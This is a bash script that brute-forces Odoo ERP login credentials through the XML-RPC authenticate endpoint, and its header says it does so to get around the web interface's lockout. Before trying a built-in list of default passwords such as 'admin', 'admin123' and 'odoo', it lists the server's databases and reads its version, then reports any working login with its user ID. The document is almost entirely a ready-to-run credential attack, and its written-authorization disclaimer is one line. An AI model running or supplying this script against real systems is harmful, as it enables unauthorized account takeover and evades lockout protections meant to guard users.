#!/bin/bash
# ─────────────────────────────────────────────────────────────
# odoo_xmlrpc_auth.sh — Test Odoo credentials via XML-RPC
# Bypasses web UI lockout. Always get written authorization.
# Usage: bash odoo_xmlrpc_auth.sh http://target:8069 dbname user
# ─────────────────────────────────────────────────────────────

HOST=${1:-"http://localhost:8069"}
DB=${2:-""}
USER=${3:-"admin"}

if [ -z "$DB" ]; then
  echo "[*] No database specified. Attempting to list databases..."
  DB_LIST=$(curl -s -X POST "${HOST}/web/database/list" \
    -H "Content-Type: application/json" \
    -d '{"jsonrpc":"2.0","method":"call","id":1,"params":{}}' \
    2>/dev/null | grep -oP '"result":\["\K[^"]+')
  echo "[+] Databases found: $DB_LIST"
  echo "[*] Set DB name as second argument"
  exit 0
fi

echo "[*] Target: $HOST"
echo "[*] Database: $DB"
echo "[*] Username: $USER"
echo "────────────────────────────────────────────"

# Get Odoo version first
VERSION=$(curl -s -X POST "${HOST}/web/webclient/version_info" \
  -H "Content-Type: application/json" \
  -d '{}' 2>/dev/null \
  | grep -oP '"server_version":"\K[^"]+')
echo "[+] Odoo version: ${VERSION:-unknown}"
echo ""

# Password list
PASSWORDS=(
  "admin" "admin123" "password" "123456"
  "odoo" "odoo123" "demo" "test"
)

for pass in "${PASSWORDS[@]}"; do
  result=$(curl -s -X POST "${HOST}/xmlrpc/2/common" \
    -H "Content-Type: text/xml" \
    -d "<?xml version='1.0'?>
<methodCall><methodName>authenticate</methodName>
<params>
  <param><value><string>${DB}</string></value></param>
  <param><value><string>${USER}</string></value></param>
  <param><value><string>${pass}</string></value></param>
  <param><value><struct></struct></value></param>
</params></methodCall>" 2>/dev/null)

  if echo "$result" | grep -q "<int>"; then
    USER_ID=$(echo "$result" | grep -oP '<int>\K[0-9]+')
    echo "[+] SUCCESS: $USER / $pass (User ID: $USER_ID)"
    exit 0
  else
    echo "[-] Failed: $USER / $pass"
  fi
  sleep 0.5
done

echo ""
echo "[*] All passwords exhausted. Try manual enumeration."
